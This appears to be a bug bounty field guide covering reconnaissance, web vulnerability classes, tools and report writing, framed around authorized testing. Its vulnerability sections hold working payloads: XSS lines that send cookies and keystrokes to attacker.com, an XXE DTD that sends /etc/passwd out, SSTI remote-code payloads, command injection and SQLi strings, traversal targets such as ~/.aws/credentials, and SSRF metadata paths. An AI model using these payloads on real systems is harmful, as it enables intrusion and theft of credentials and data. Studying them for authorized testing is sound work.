# Bug Bounty Hunter's Field Guide

```
  ╔══════════════════════════════════════════════════════╗
  ║         BUG BOUNTY HUNTER'S FIELD GUIDE             ║
  ║              Authorized Security Research            ║
  ╚══════════════════════════════════════════════════════╝
```

> **Scope Principle**: Only test systems you have explicit written permission to test.
> Bug bounty programs grant this permission within defined scope. Never exceed it.

---

## Table of Contents

1. [Mindset & Setup](#1-mindset--setup)
2. [Reconnaissance](#2-reconnaissance)
3. [Subdomain & Asset Enumeration](#3-subdomain--asset-enumeration)
4. [Web Application Testing](#4-web-application-testing)
5. [Vulnerability Classes](#5-vulnerability-classes)
6. [API & Mobile Testing](#6-api--mobile-testing)
7. [Business Logic Flaws](#7-business-logic-flaws)
8. [Reporting](#8-reporting)
9. [Tools Reference](#9-tools-reference)

---

## 1. Mindset & Setup

### The Hunter's Workflow

```
┌─────────────────────────────────────────────────────────┐
│                  RECON → MAP → ATTACK → REPORT          │
│                                                         │
│   Passive     Active      Exploit    Document           │
│   Recon  ──▶  Recon  ──▶  Chains ──▶ & Submit          │
│     │           │            │           │              │
│   OSINT      Scanning    Validate    PoC + Impact       │
└─────────────────────────────────────────────────────────┘
```

### Platform Setup

| Platform       | Best For                        | Payout Range     |
|----------------|---------------------------------|------------------|
| HackerOne      | Enterprise programs, triage team | $50–$100k+      |
| Bugcrowd       | Wide variety, bounty tables      | $50–$50k+       |
| Intigriti      | European targets, fast payouts   | €50–€20k+       |
| Synack          | Private, vetted researchers      | $100–$100k+     |
| Yeswehack      | French/European programs         | €50–€15k+       |

### Essential Workspace

```bash
# Directory structure
~/bugbounty/
├── targets/
│   └── <target>/
│       ├── recon/        # subdomains, IPs, emails
│       ├── scans/        # nuclei, nmap output
│       ├── burp/         # saved project files
│       ├── screenshots/  # eyewitness output
│       └── reports/      # draft + submitted
├── tools/
└── wordlists/
```

---

## 2. Reconnaissance

### Passive Reconnaissance

```
 INTERNET
    │
    ▼
┌───────────────────────────────────────────┐
│              PASSIVE RECON                │
│                                           │
│  ┌─────────┐  ┌─────────┐  ┌──────────┐  │
│  │  WHOIS  │  │  DNS    │  │ Google   │  │
│  │ Records │  │ History │  │ Dorking  │  │
│  └─────────┘  └─────────┘  └──────────┘  │
│  ┌─────────┐  ┌─────────┐  ┌──────────┐  │
│  │Shodan / │  │ GitHub  │  │ Wayback  │  │
│  │Censys   │  │ Leaks   │  │ Machine  │  │
│  └─────────┘  └─────────┘  └──────────┘  │
└───────────────────────────────────────────┘
```

#### Google Dork Cheatsheet

```
site:target.com                        # All indexed pages
site:target.com filetype:pdf           # PDF files
site:target.com inurl:admin            # Admin panels
site:target.com intitle:"index of"     # Open directories
site:target.com ext:env OR ext:log     # Sensitive files
"target.com" inurl:api                 # API endpoints
site:target.com -www                   # Non-www subdomains
```

#### OSINT Sources

```
Shodan:   shodan search hostname:target.com
Censys:   certificates.parsed.names: target.com
crt.sh:   %.target.com  (certificate transparency)
FOFA:     domain="target.com"
FullHunt: domain:target.com
```

### Active Reconnaissance

```
Target Scope
    │
    ├── DNS Brute Force ──────────────▶ Subdomains
    │       └── dnsx / massdns
    │
    ├── Port Scanning ────────────────▶ Open Services
    │       └── nmap / masscan
    │
    ├── Web Crawling ─────────────────▶ Endpoints & Params
    │       └── katana / gospider
    │
    └── Screenshot ───────────────────▶ Visual Map
            └── eyewitness / gowitness
```

---

## 3. Subdomain & Asset Enumeration

### Subdomain Discovery Pipeline

```
┌──────────────────────────────────────────────────────┐
│                  SUBDOMAIN PIPELINE                  │
│                                                      │
│  Passive Sources          Active Brute Force         │
│  ┌──────────────┐         ┌─────────────────┐        │
│  │ subfinder    │         │ gobuster dns    │        │
│  │ amass        │────┐    │ ffuf            │────┐   │
│  │ crt.sh       │    │    │ dnsx            │    │   │
│  │ github-subds │    │    └─────────────────┘    │   │
│  └──────────────┘    │                           │   │
│                      ▼                           ▼   │
│              ┌───────────────┐                       │
│              │  Dedup & Sort │◀──────────────────────┘│
│              └───────┬───────┘                       │
│                      │                               │
│              ┌───────▼───────┐                       │
│              │  Resolve IPs  │  ← dnsx -a -resp      │
│              └───────┬───────┘                       │
│                      │                               │
│              ┌───────▼───────┐                       │
│              │ HTTP Probe    │  ← httpx -title -sc   │
│              └───────┬───────┘                       │
│                      │                               │
│              ┌───────▼───────┐                       │
│              │  Screenshot   │  ← gowitness           │
│              └───────────────┘                       │
└──────────────────────────────────────────────────────┘
```

#### One-liner Pipeline

```bash
subfinder -d target.com -silent | \
  anew subdomains.txt | \
  dnsx -silent -a -resp | \
  httpx -title -status-code -tech-detect \
  -o live_hosts.txt
```

### Subdomain Takeover

```
 Normal Flow:               Takeover Scenario:
 ┌──────────┐               ┌──────────┐
 │ sub.app  │──CNAME──▶     │ sub.app  │──CNAME──▶  ✗ (deleted)
 │  .com    │  pointing to  │  .com    │    pointing to
 └──────────┘  service.com  └──────────┘    github.io
                                              ↑
                                          Attacker claims
                                          this page!
```

**Detection:**
```bash
# Check for dangling CNAMEs
subzy run --targets subdomains.txt
nuclei -t takeovers/ -l live_hosts.txt
```

**Vulnerable services**: GitHub Pages, Heroku, Fastly, Zendesk, AWS S3, Shopify

---

## 4. Web Application Testing

### Attack Surface Map

```
                    ┌─────────────────────┐
                    │    Web Application  │
                    └──────────┬──────────┘
                               │
         ┌─────────────────────┼─────────────────────┐
         │                     │                     │
    ┌────▼────┐          ┌─────▼─────┐         ┌────▼────┐
    │Frontend │          │  Backend  │         │  APIs   │
    │  (JS)   │          │ (Server)  │         │ /v1/... │
    └────┬────┘          └─────┬─────┘         └────┬────┘
         │                     │                     │
    XSS  │              SQLi   │             IDOR    │
    CSRF │              SSRF   │             AuthN   │
    DOM  │              XXE    │             Rate    │
    Open │              RCE    │             Limit   │
   Redir │              Path   │             Mass    │
         │              Trav.  │             Assign. │
```

### Burp Suite Workflow

```
Browser ──▶ Burp Proxy ──▶ Target
              │
              ├── Intercept & Modify Requests
              ├── Repeater (manual testing)
              ├── Intruder (fuzzing)
              ├── Scanner (automated)
              └── Extensions:
                    ├── Param Miner
                    ├── Turbo Intruder
                    ├── Auth Analyzer
                    └── JWT Editor
```

---

## 5. Vulnerability Classes

### 5.1 Cross-Site Scripting (XSS)

```
 REFLECTED XSS:
 User Input ──▶ Server ──▶ Response (input reflected) ──▶ Browser Executes

 STORED XSS:
 Attacker Input ──▶ Database ──▶ Victim Views Page ──▶ Browser Executes

 DOM XSS:
 URL/Input ──▶ JS reads (source) ──▶ JS writes (sink) ──▶ Executes
```

**Key Techniques:**

```javascript
// Basic payloads
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)

// Filter bypasses
<ScRiPt>alert(1)</ScRiPt>          // case variation
<img src=x onerror="alert`1`">     // template literals
"><script>alert(1)</script>        // break out of attribute
';alert(1)//                       // JS context injection
<script>alert(1)         // unicode escape

// CSP Bypass vectors
<script src=//attacker.com/x.js>   // external script
<base href=//attacker.com>         // base tag hijack
<link rel=import href=//...>       // HTML imports
```

**Sink & Source Reference:**

```
Sources (attacker-controlled input):
  location.hash, location.search, document.referrer,
  window.name, postMessage data, localStorage

Sinks (dangerous JS functions):
  document.write(), innerHTML, eval(), setTimeout(str),
  setInterval(str), location.href = , src = , Function()
```

**Impact Escalation:**
```javascript
// Session hijack
fetch('//attacker.com/?c='+document.cookie)

// Keylogger
document.onkeypress = e => fetch('//attacker.com/?k='+e.key)

// CSRF via XSS
fetch('/api/change-email',{method:'POST',body:'email=evil@x.com',credentials:'include'})
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **dalfox** | Fast automated XSS scanner | `dalfox url "https://target.com/page?q=FUZZ"` |
| **XSStrike** | XSS detection + WAF-bypass payload gen | `python3 xsstrike.py -u "https://target.com/?q=test"` |
| **Burp Suite** | Manual intercept, Repeater, Intruder fuzzing | Proxy → Repeater → craft payloads |
| **DOM Invader** | Browser-based DOM XSS source/sink tracing | Burp browser → DevTools → DOM Invader tab |
| **XSSHunter** | Blind XSS callback capture | Host payload: `"><script src=//xsshunter.com/x.js>` |
| **Nuclei** | Template-based XSS detection at scale | `nuclei -l hosts.txt -tags xss` |

---

### 5.2 SQL Injection

```
 Normal Query:
 SELECT * FROM users WHERE id = '123'
                                 ▲
                          User controlled

 Injected Query:
 SELECT * FROM users WHERE id = '1' OR '1'='1'--'
                                  ▲─────────────┘
                            Injected payload
```

**Detection Cheatsheet:**

```sql
-- Error-based detection
'
''
`
')
"))
-- Boolean-based
' AND 1=1--
' AND 1=2--
-- Time-based
'; WAITFOR DELAY '0:0:5'--   (MSSQL)
'; SELECT SLEEP(5)--          (MySQL)
'; SELECT pg_sleep(5)--       (PostgreSQL)
```

**Exploitation with SQLMap:**

```bash
# Basic detection
sqlmap -u "https://target.com/page?id=1" --batch

# With cookies (authenticated)
sqlmap -u "https://target.com/api/user" \
  --cookie="session=abc123" \
  --data="id=1" \
  --method=POST \
  --dbs

# Dump table
sqlmap -u "..." -D database_name -T users --dump

# WAF bypass
sqlmap -u "..." --tamper=space2comment,between,randomcase
```

**Manual Exploitation:**

```sql
-- UNION-based (find column count first)
' ORDER BY 5--         (increment until error)
' UNION SELECT 1,2,3--

-- Error-based (MySQL)
' AND extractvalue(1,concat(0x7e,version()))--

-- Blind (boolean)
' AND SUBSTRING(username,1,1)='a'--

-- Out-of-band
'; exec xp_cmdshell('nslookup attacker.com')--
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **sqlmap** | Automated detection + exploitation | `sqlmap -u "https://target.com/?id=1" --batch --dbs` |
| **Ghauri** | Modern sqlmap alternative, better WAF bypass | `ghauri -u "https://target.com/?id=1" --dbs` |
| **Burp Suite Intruder** | Manual payload fuzzing for blind SQLi | Load SQLi wordlist from SecLists |
| **BBQSQL** | Blind SQLi binary-search framework | `bbqsql` (interactive config) |
| **Nuclei** | SQLi template scanning | `nuclei -l hosts.txt -tags sqli` |
| **HackBar** | Browser extension for quick payload injection | Firefox/Chrome extension |

---

### 5.3 Server-Side Request Forgery (SSRF)

```
                    ┌─────────────────────────┐
  Attacker ──────▶  │     Web Application     │
  (sends URL)       │                         │
                    │  Server makes request   │──────▶  Internal Network
                    │  to attacker's URL      │          169.254.169.254
                    └─────────────────────────┘          10.0.0.x
                                                          localhost
```

**Detection Points:**
```
- URL parameters: ?url=, ?path=, ?file=, ?redirect=
- Webhooks / callback URLs
- PDF/image generators (wkhtmltopdf, puppeteer)
- Import/fetch by URL features
- XML parsers with external entities
```

**Payloads:**

```
# Internal network
http://localhost/admin
http://127.0.0.1:8080
http://0.0.0.0/
http://[::1]/

# AWS Metadata (most impactful)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# GCP Metadata
http://metadata.google.internal/computeMetadata/v1/
  (with header: Metadata-Flavor: Google)

# Filter bypass
http://2130706433/         (decimal IP = 127.0.0.1)
http://0x7f000001/         (hex IP)
http://127.1/              (short form)
http://spoofed.attacker.com/ (DNS rebinding)
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **SSRFmap** | Automated SSRF exploitation + cloud metadata | `python3 ssrfmap.py -r req.txt -p url` |
| **Gopherus** | Generate Gopher payloads for protocol escalation | `python3 gopherus.py --exploit smtp` |
| **interactsh** | OOB callback server for blind SSRF detection | `interactsh-client` → use generated URL as payload |
| **Burp Collaborator** | Burp's built-in OOB interaction capture | Burp → Collaborator → "Copy to clipboard" |
| **ffuf** | Fuzz parameters for SSRF entry points | `ffuf -u https://target.com/?FUZZ=http://169.254.169.254 -w params.txt` |
| **Nuclei** | SSRF template scanning | `nuclei -l hosts.txt -tags ssrf` |

---

### 5.4 Insecure Direct Object Reference (IDOR)

```
 Legitimate request:
 GET /api/document/1234    ← Your doc ID
 Authorization: Bearer your_token
 Response: {"content": "your data"}

 IDOR attack:
 GET /api/document/1235    ← Someone else's doc ID
 Authorization: Bearer your_token
 Response: {"content": "victim's data"}  ← ✗ VULNERABLE!
```

**Testing Methodology:**

```
1. Create two accounts (A and B)
2. As account A, perform all actions and capture requests
3. Replace account A's IDs with account B's IDs
4. Send with account A's session — if data returns = IDOR

IDs to look for:
  - Integer IDs:    /user/1337
  - UUIDs:          /doc/550e8400-e29b-41d4-a716...
  - Encoded IDs:    base64 decode → modify → re-encode
  - Hashed IDs:     MD5/SHA1 of predictable values
```

**Common Locations:**
```
GET  /api/v1/users/{id}
POST /api/messages/send (to_user_id parameter)
GET  /download?file_id=xxx
PUT  /api/profile/{id} (change other users' data)
DELETE /api/posts/{id}
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **Burp Autorize** | Auto-replays requests with a lower-priv session | Burp extension → set victim cookie → browse as attacker |
| **Auth Analyzer** | Tests multiple auth contexts simultaneously | Burp extension → configure session headers |
| **Burp Repeater** | Manual ID swapping and response comparison | Right-click request → Send to Repeater |
| **Param Miner** | Discovers hidden/undocumented parameters | Burp extension → right-click → Guess params |
| **ffuf** | Fuzz ID ranges to find accessible objects | `ffuf -u https://target.com/api/doc/FUZZ -w ids.txt -mc 200` |

---

### 5.5 XML External Entity (XXE)

```
 Normal XML:              Malicious XML:
 ┌──────────────┐         ┌────────────────────────────────┐
 │ <user>       │         │ <?xml version="1.0"?>          │
 │  <name>Bob  │         │ <!DOCTYPE foo [                 │
 │  </name>     │         │   <!ENTITY xxe SYSTEM          │
 │ </user>      │         │    "file:///etc/passwd">        │
 └──────────────┘         │ ]>                             │
                          │ <user><name>&xxe;</name></user>│
                          └────────────────────────────────┘
```

**Payload Templates:**

```xml
<!-- Local file read -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>

<!-- SSRF via XXE -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>

<!-- Blind XXE (out-of-band) -->
<!DOCTYPE foo [<!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">
%remote;]>

<!-- evil.dtd on attacker server -->
<!ENTITY % data SYSTEM "file:///etc/passwd">
<!ENTITY % exfil "<!ENTITY send SYSTEM 'http://attacker.com/?x=%data;'>">
%exfil;
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **XXEinjector** | Automated XXE exploitation + file extraction | `ruby XXEinjector.rb --host=attacker.com --file=/etc/passwd --path=req.txt` |
| **Burp Suite** | Swap Content-Type to XML, inject entities manually | Repeater → change `application/json` → `application/xml` |
| **interactsh** | Capture blind OOB XXE DNS/HTTP callbacks | Use `https://<id>.interactsh.com` in SYSTEM entity |
| **Nuclei** | XXE detection templates | `nuclei -l hosts.txt -tags xxe` |
| **DTD generator** | Craft blind OOB DTD files for exfil | Host evil.dtd on attacker VPS |

---

### 5.6 Open Redirect

```
 Legitimate use:
 /redirect?url=https://trusted.com/page

 Attack:
 /redirect?url=https://evil.com/phish

 Chained attack:
 OAuth flow → redirect_uri=//evil.com → steal tokens
```

**Payload List:**

```
https://evil.com
//evil.com
///evil.com
/\evil.com
%2F%2Fevil.com
javascript:alert(1)           // in some contexts = XSS
data:text/html,<script>...    // in legacy browsers
https://trusted.com.evil.com  // confusing subdomain
https://trusted.com@evil.com  // @ trick
```

**Impact:** Phishing, OAuth token theft, credential harvesting

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **OpenRedireX** | Automated open redirect fuzzer across param list | `python3 openredirex.py -l urls.txt -p payloads.txt` |
| **ffuf** | Fuzz known redirect parameters with payloads | `ffuf -u "https://target.com/redir?url=FUZZ" -w redirects.txt` |
| **gf** | Extract URLs with redirect params from gau output | `gau target.com \| gf redirect` |
| **Burp Suite** | Intercept and modify redirect destination | Match & Replace rule on `Location:` header |
| **Nuclei** | Redirect template scanning | `nuclei -l hosts.txt -tags redirect` |

---

### 5.7 Server-Side Template Injection (SSTI)

```
 Template Engine renders user input:
 Hello {{name}}!   →   Hello Bob!   (safe)
 Hello {{7*7}}!    →   Hello 49!    (vulnerable!)
```

**Detection Polyglot:**

```
${{<%[%'"}}%\.  ← If error, template engine confirmed
{{7*7}}         → 49   (Jinja2, Twig)
${7*7}          → 49   (Freemarker, Smarty)
<%= 7*7 %>      → 49   (ERB, EJS)
#{7*7}          → 49   (Ruby)
```

**Exploitation by Engine:**

```python
# Jinja2 (Python) - RCE
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}

# Freemarker (Java) - RCE
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# Smarty (PHP) - RCE
{php}system('id');{/php}

# Pebble (Java)
{% set cmd = 'id' %}{% set exec = ''.class.forName('java.lang.Runtime').getMethod('exec',''.class).invoke(''.class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),cmd) %}
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **tplmap** | Automated SSTI detection + RCE exploitation | `python3 tplmap.py -u "https://target.com/?name=test"` |
| **SSTImap** | Modern multi-engine SSTI scanner | `python3 sstimap.py -u "https://target.com/?t=FUZZ"` |
| **Burp Suite** | Manual payload injection + response diffing | Send polyglot `${{<%[%'"}}%\.` and watch for errors |
| **Nuclei** | SSTI template detection | `nuclei -l hosts.txt -tags ssti` |

---

### 5.8 Authentication & Session Flaws

```
 Authentication Attack Surface:
 ┌────────────────────────────────────────────┐
 │  Login Form     ← brute force, user enum   │
 │  Forgot Pass    ← token prediction, leakage│
 │  MFA            ← bypass, brute force code │
 │  Session Tokens ← weak entropy, fixation   │
 │  JWT            ← alg:none, weak secret    │
 │  OAuth          ← state bypass, redirect   │
 └────────────────────────────────────────────┘
```

**JWT Attacks:**

```bash
# 1. Algorithm confusion (RS256 → HS256)
# Decode header, change alg to HS256
# Sign with public key as HMAC secret

# 2. None algorithm
# {"alg":"none","typ":"JWT"}
# Remove signature entirely

# 3. Weak secret brute force
hashcat -a 0 -m 16500 <jwt> /usr/share/wordlists/rockyou.txt

# 4. Kid header injection
{"kid": "../../dev/null"}   # sign with empty string
{"kid": "' UNION SELECT 'secret"}  # SQL injection in kid
```

**Password Reset Flaws:**

```
- Token in HTTP Referer header
- Predictable token (timestamp-based, sequential)
- Long-lived token (doesn't expire)
- Token not invalidated after use
- Host header injection in reset email:
  Host: evil.com  → link goes to evil.com/reset?token=...
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **jwt_tool** | JWT decode, tamper, sign, attack (alg:none, RS→HS) | `python3 jwt_tool.py <token> -X a` |
| **hashcat** | Brute force JWT HMAC secret | `hashcat -a 0 -m 16500 <token> rockyou.txt` |
| **Burp JWT Editor** | GUI JWT manipulation inside Burp | Burp extension → JWT Editor tab in Repeater |
| **Auth Analyzer** | Compare responses across privilege levels | Burp extension → set sessions for admin/user/anon |
| **Hydra** | Login form brute forcing | `hydra -l admin -P rockyou.txt target.com http-post-form "/login:u=^USER^&p=^PASS^:Invalid"` |
| **Burp Intruder** | MFA code brute force (000000–999999) | Payload: number range 0–999999, step 1 |

---

### 5.9 Path Traversal & LFI

```
 Intended:  /app/files/report.pdf
            ↓
 Attacked:  /app/files/../../../etc/passwd
```

**Payloads:**

```
../../../etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd     (URL encoded)
....//....//....//etc/passwd     (double dot bypass)
..%252F..%252F                   (double URL encode)
%2e%2e%2f%2e%2e%2f               (encoded slashes)
/etc/passwd%00.jpg               (null byte - older PHP)
```

**High-Value Target Files:**

```
Linux:
  /etc/passwd, /etc/shadow, /etc/hosts
  /proc/self/environ (env vars, sometimes secrets)
  /proc/self/cmdline
  ~/.ssh/id_rsa, ~/.aws/credentials
  /var/log/apache2/access.log (for log poisoning → RCE)
  /app/config.php, /app/.env

Windows:
  C:\Windows\win.ini
  C:\Windows\System32\drivers\etc\hosts
  C:\inetpub\wwwroot\web.config
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **dotdotpwn** | Traversal fuzzer across multiple protocols | `perl dotdotpwn.pl -m http -h target.com -q -s` |
| **LFImap** | LFI scanner and automatic exploitation | `python3 lfimap.py -U "https://target.com/?page=FUZZ"` |
| **ffuf** | Fuzz path parameters with traversal wordlists | `ffuf -u "https://target.com/file?path=FUZZ" -w traversal.txt` |
| **Burp Suite** | Manual encoding of traversal sequences | Repeater → encode `../` variants in Inspector |
| **Nuclei** | LFI/path traversal templates | `nuclei -l hosts.txt -tags lfi,traversal` |

---

### 5.10 Remote Code Execution (RCE)

```
 RCE Chain (common):
 ┌──────┐    ┌──────┐    ┌──────┐    ┌──────────┐
 │ File │───▶│Unrestr│───▶│Upload│───▶│ Execute  │
 │Upload│    │icted │    │ .php │    │Shell/Cmd │
 └──────┘    └──────┘    └──────┘    └──────────┘

 Other RCE vectors:
 - Deserialization (Java, PHP, Python pickle)
 - Log4Shell (Log4j JNDI injection)
 - Command injection in system() calls
 - Template injection reaching OS commands
```

**File Upload Bypass:**

```
Content-Type bypass:
  image/jpeg → still upload .php

Extension bypass:
  .php → .php5, .phtml, .phar, .php.jpg, .php%00.jpg

Double extension:
  shell.php.jpg (if Apache misconfigured)

Magic bytes:
  Add GIF89a; before PHP code in file

Polyglot:
  Valid image that is also valid PHP
```

**Command Injection:**

```bash
# In URL params, form fields, headers
; id
| id
& id
|| id
&& id
`id`
$(id)
%0aid   (newline)

# Filter bypass
;i${IFS}d
;$(printf "\x69\x64")
;{id}
```

**Common Tools:**

| Tool | Purpose | Key Command |
|------|---------|-------------|
| **commix** | Automated command injection detection + shell | `python3 commix.py -u "https://target.com/?cmd=test"` |
| **ysoserial** | Generate Java deserialization gadget chains | `java -jar ysoserial.jar CommonsCollections6 "id" > payload.ser` |
| **PHPGGC** | PHP deserialization gadget chain generator | `php phpggc Laravel/RCE1 system id` |
| **weevely** | PHP web shell generator + C2 client | `weevely generate password shell.php` |
| **Metasploit** | Post-exploitation, file upload exploit modules | `msfconsole` → `use exploit/multi/handler` |
| **Nuclei** | RCE CVE templates (Log4Shell, Spring4Shell, etc.) | `nuclei -l hosts.txt -tags rce,cve` |

---

## 6. API & Mobile Testing

### REST API Testing

```
 API Attack Surface:
 ┌───────────────────────────────────────────┐
 │  Endpoint Discovery                       │
 │    /api/v1/  /api/v2/  /graphql           │
 │                                           │
 │  Verb Tampering                           │
 │    GET → POST/PUT/DELETE/PATCH            │
 │                                           │
 │  Version Downgrade                        │
 │    /api/v2/users → /api/v1/users          │
 │    (v1 may lack security controls)        │
 │                                           │
 │  Mass Assignment                          │
 │    POST /user {"name":"x","role":"admin"} │
 │                                           │
 │  Rate Limiting                            │
 │    X-Forwarded-For: 1.2.3.4 rotation      │
 └───────────────────────────────────────────┘
```

**GraphQL Specific:**

```graphql
# Introspection (discover schema)
{ __schema { types { name fields { name } } } }

# Batch query attack (bypass rate limiting)
[{"query":"mutation{login(u:\"a\",p:\"1\")}"},
 {"query":"mutation{login(u:\"a\",p:\"2\")}"},...]

# Field suggestion (if introspection disabled)
{ user { passward } }  ← typo triggers "Did you mean: password?"

# Alias attack
{ a: login(pass:"1") b: login(pass:"2") c: login(pass:"3") }
```

---

## 7. Business Logic Flaws

```
 Logic Flaw Examples:

 ┌─────────────────────────────────────────┐
 │ 1. NEGATIVE QUANTITY                    │
 │    Cart: item qty = -1 → get refund     │
 │                                         │
 │ 2. PRICE MANIPULATION                   │
 │    Intercept checkout, modify price=0.1 │
 │                                         │
 │ 3. COUPON REUSE                         │
 │    Apply same coupon multiple times     │
 │                                         │
 │ 4. WORKFLOW BYPASS                      │
 │    Skip step 2 of checkout → free items │
 │                                         │
 │ 5. RACE CONDITIONS                      │
 │    Redeem gift card twice simultaneously│
 │    Withdraw balance twice in parallel   │
 │                                         │
 │ 6. PRIVILEGE ESCALATION                 │
 │    Invite-only: forge invitation email  │
 │    Admin endpoint: no authz check       │
 └─────────────────────────────────────────┘
```

**Race Condition Testing:**

```python
# Turbo Intruder script (Burp extension)
# Send 20 requests simultaneously
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=20,
                           requestsPerConnection=1,
                           pipeline=False)
    for i in range(20):
        engine.queue(target.req)

def handleResponse(req, interesting):
    if '200' in req.response:
        table.add(req)
```

---

## 8. Reporting

### Severity Ratings (CVSS-aligned)

```
┌──────────────────────────────────────────────────────┐
│  CRITICAL (9.0-10.0)                                 │
│  └── Unauthenticated RCE, SQLi on admin DB,          │
│      account takeover of all users                   │
│                                                      │
│  HIGH (7.0-8.9)                                      │
│  └── Authenticated RCE, stored XSS (wide impact),   │
│      SSRF to internal services, privilege escalation │
│                                                      │
│  MEDIUM (4.0-6.9)                                    │
│  └── Reflected XSS, IDOR (limited data), CSRF        │
│      on sensitive actions, open redirect             │
│                                                      │
│  LOW (0.1-3.9)                                       │
│  └── Information disclosure, missing headers,        │
│      self-XSS, no-impact IDOR                        │
└──────────────────────────────────────────────────────┘
```

### Report Template

```
## Vulnerability: [Name]

**Severity:** Critical / High / Medium / Low
**CWE:** CWE-XXX
**CVSS Score:** X.X (Vector: ...)

### Summary
One paragraph: what is vulnerable, what an attacker can do, impact.

### Steps to Reproduce
1. Log in to https://target.com
2. Navigate to /profile
3. Intercept request with Burp Suite
4. Modify parameter `id` from `1337` to `1338`
5. Observe response contains victim's data

### Proof of Concept
[Screenshot / Video / Code]

### Impact
What data/functionality is at risk. Who is affected.
Worst-case scenario if fully exploited.

### Remediation
Specific, actionable fix recommendation.
```

### Report Writing Tips

```
DO:
  ✓ Clear reproduction steps (step-by-step)
  ✓ Annotated screenshots
  ✓ Proof of concept that shows impact
  ✓ Explain the root cause
  ✓ Suggest remediation
  ✓ State scope compliance explicitly

DON'T:
  ✗ Exaggerate severity
  ✗ Submit duplicates without checking
  ✗ Access data beyond what proves the bug
  ✗ Automate scans on production (unless permitted)
  ✗ Test out-of-scope assets
```

---

## 9. Tools Reference

### Essential Toolkit

```
RECON:
  subfinder      – passive subdomain enumeration
  amass          – active/passive subdomain enum
  httpx          – HTTP probing and fingerprinting
  nmap           – port scanning and service detection
  eyewitness     – website screenshots at scale
  katana         – web crawler / endpoint discovery
  gau            – fetch known URLs from AlienVault, Wayback

FUZZING:
  ffuf           – fast web fuzzer (dirs, params, subdomains)
  feroxbuster    – recursive content discovery
  wfuzz          – flexible web fuzzer

VULNERABILITY SCANNING:
  nuclei         – template-based vulnerability scanner
  nikto          – web server misconfiguration scanner
  dalfox         – XSS scanner

EXPLOITATION:
  sqlmap         – automated SQL injection
  XSStrike       – XSS detection and exploitation
  jwt_tool       – JWT analysis and attacks
  SSRFmap        – SSRF exploitation
  commix         – command injection automation

PROXY / INTERCEPT:
  Burp Suite Pro – industry standard (essential)
  OWASP ZAP      – open source alternative

WORDLISTS:
  SecLists       – comprehensive (github.com/danielmiessler/SecLists)
  OneListForAll  – merged mega wordlist
```

### Nuclei Quick Reference

```bash
# Scan with all templates
nuclei -l live_hosts.txt -o results.txt

# Specific severity
nuclei -l live_hosts.txt -severity critical,high

# Technology-specific
nuclei -l hosts.txt -tags wordpress,apache

# CVE scan
nuclei -l hosts.txt -tags cve -severity critical

# Custom template
nuclei -u https://target.com -t ./my-template.yaml
```

### Nuclei Template Example

```yaml
id: custom-api-key-exposure
info:
  name: API Key in Response
  severity: high
  tags: exposure,api

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/config"
    matchers:
      - type: regex
        regex:
          - "api_key[\"']?\\s*[:=]\\s*[\"']?[A-Za-z0-9]{32,}"
```

---

## Legal & Ethics Reminder

```
┌──────────────────────────────────────────────────────┐
│  BEFORE YOU START — ALWAYS VERIFY:                   │
│                                                      │
│  ☐ Target is listed in program scope                 │
│  ☐ Subdomain/IP is in scope (check carefully)        │
│  ☐ You understand what is OUT of scope               │
│  ☐ No automated scanning unless explicitly allowed   │
│  ☐ Do not access/exfiltrate real user data           │
│  ☐ Stop and report — don't continue exploiting       │
│  ☐ Save all evidence (timestamps, request/response)  │
│                                                      │
│  Bug bounty programs are legal contracts.            │
│  Violating scope = unauthorized access = illegal.    │
└──────────────────────────────────────────────────────┘
```
